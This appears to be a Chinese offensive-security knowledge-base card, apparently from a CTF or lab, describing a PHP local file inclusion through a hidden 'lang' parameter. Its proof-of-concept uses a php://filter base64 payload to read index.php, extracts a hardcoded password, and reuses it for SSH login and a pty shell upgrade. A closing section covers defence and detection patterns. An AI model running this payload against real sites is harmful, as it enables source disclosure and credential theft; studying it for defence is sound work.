---
id: web-php-file-inclusion-lang-param-php-filter-source-hardcoded-ssh-credential
title: 隐藏 lang 参数 LFI + php://filter base64 读 index.php 源码：include 拼接 .php 后缀使 resource=index 生效，源码硬编码口令与页脚署名拼出 SSH 凭据登录主机
type: scenario
domain: web
path: web/php/file-inclusion
technique: hidden-lang-param-php-filter-source-read-hardcoded-ssh-credential
tags:
- php
- lfi
- php-filter
- file-inclusion
- credential-reuse
- ssh
- hardcoded-password
- initial-access
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1437
  verified_at: '2026-12-20T19:25:20+08:00'
  notes: 已对照原文与图片核对：HTML 注释泄露 lang、php://filter/resource=index 因 include 拼 .php 后缀、源码硬编码口令+页脚署名登录 SSH 3333 均与截图一致；已把 333 端口笔误修正为 3333；未实际复现
url: /docs/web/php/file-inclusion/web-php-file-inclusion-lang-param-php-filter-source-hardcoded-ssh-credential/
draft: false
kb_aliases:
- lang 参数 LFI
- 隐藏参数 HTML 注释泄露
- php://filter 读源码拿 SSH 密码
- 源码硬编码密码 SSH 登录
- 页脚作者名当用户名
- include 拼接 .php 后缀 resource 省略扩展名
---

## 一句话结论

页面 HTML 注释里泄露隐藏参数 `lang`（`<!-- <a ... href="/?lang=fr">Fr</a> -->`）；`?lang=fr` 能切换语言，说明它被拼进 `include($_GET['lang'].".php")`——由于代码会补 `.php` 后缀，用 `?lang=php://filter/convert.base64-encode/resource=index` 即可读到 index.php 的 base64 源码；解码拿到硬编码的 `$password`，再用页面页脚的署名（作者名）当用户名，SSH（非标端口）直接登录拿到 shell。

## 原理

- 目标仅开放少量端口（80 http、111 rpcbind、3333 ssh、48920 rpcbind）；dirb 扫出的 /admin、/backup、/secret、/shell 等大小均为 0，没有可用入口。
- 看 index 源码：HTML 注释里有一行 `<!-- <a class="nav-link active" href="/?lang=fr">Fr</a> -->`，泄露 `lang` 参数；`?lang=fr` 时页面变法语，说明参数被用于加载语言文件。
- 尝试文件包含：`?lang=php://filter/convert.base64-encode/resource=index` 的响应是 base64，解码即得 index.php 源码：
  ```php
  <?php
  $password = "********";          // 硬编码口令，注释写着 I have to remember it
  if (isset($_GET['lang'])) { include($_GET['lang'].".php"); }
  ?>
  ...
  <p>Made by <a href="#">@<author></a></p>
  ```
- **后缀细节**：`include($_GET['lang'].".php")` 会在参数值后再拼 `.php`。所以 resource 要写 `index`（不带扩展名），拼成 `php://filter/convert.base64-encode/resource=index.php`；若写 `resource=index.php` 反而变成 `index.php.php`。
- **凭据来源**：源码里的 `$password` 是硬编码明文；用户名来自页面页脚的署名（作者名）。用 `ssh -p 3333 <author>@<host>` + 该口令登录成功（端口 3333 由 nmap 全端口扫描发现）。
- 登录后是 Python 交互提示符（Python 2.7.9），`import pty; pty.spawn("/bin/bash")` 换成 bash，读用户目录下的 flag1，再继续本机提权（见同文其它卡）。

## 触发条件

- PHP 应用把 GET 参数拼进 include（可能带固定后缀拼接），且未过滤 `php://`、`filter` 等关键字；
- 参数名可从页面注释/前端/链接泄露（本例为 HTML 注释）；
- 同源码或页面上能找到登录凭据（硬编码口令）和对应用户名线索；
- 目标开放 SSH（可能在非标准端口，需 nmap 全端口发现）。

## 利用步骤

1. view-source 看页面源码，找注释里的隐藏参数（如 `lang`）。
2. 访问 `?lang=fr` 确认参数生效；用 `?lang=php://filter/convert.base64-encode/resource=index` 读 index.php（include 会补 `.php`，resource 不带扩展名）。
3. base64 解码源码：确认 `include($_GET['lang'].'.php')`，并拿到硬编码 `$password` 与页脚作者署名。
4. 用作者名当用户名、硬编码口令登录 SSH（`ssh -p 3333 user@host`）；在 Python shell 里 `import pty; pty.spawn("/bin/bash")`。
5. 读该用户目录的 flag1，继续后续本机提权。

## PoC

```http
GET /?lang=php://filter/convert.base64-encode/resource=index HTTP/1.1
Host: target
```

```bash
curl -s 'http://target/?lang=php://filter/convert.base64-encode/resource=index' | base64 -d
# 得到 index.php 源码：
#   $password = "***";               // 硬编码凭据
#   include($_GET['lang'].".php");   // 参数后拼 .php
#   ... Made by @<author> ...         // 用户名线索
ssh -p 3333 <author>@target          # 输入源码里的口令
>>> import pty; pty.spawn("/bin/bash")
```

## 变体与关联

- 变体：后缀可能是 `.php`、`.inc`、`.tpl` 等，按代码决定 resource 是否带扩展名；也可写 `php://filter/read=convert.base64-encode/resource=...`。
- 变体：没有 HTML 注释时，可从 JS/链接/参数 fuzz 找隐藏参数；凭据也可能来自配置文件、注释或备份文件。
- 关联：[[web-php-file-inclusion-php-filter-base64-source-read]]（php://filter base64 读源码基础原语）、[[web-php-file-inclusion-lfi-backup-multilayer-base64-ssh-credential]]（LFI 读备份多层 base64 口令后 SSH 复用）、[[web-php-file-inclusion-data-base64-keyword-waf-bypass]]（关键字黑名单绕过）。
- 边界：`php://` 被过滤时需换关键字绕过或别的读文件原语；凭据不是明文时需另行破解。

## 检测与防御

- 防御：include 参数用固定白名单映射，不把用户输入直接交给 include；源码不硬编码口令；页面/注释不泄露参数名与用户名；SSH 限制来源并禁用口令登录。
- 检测：请求参数出现 `php://filter`、`convert.base64-encode`、`resource=`；对非标端口的 SSH 登录尝试；同一来源先访问 Web 再 SSH 的关联行为。
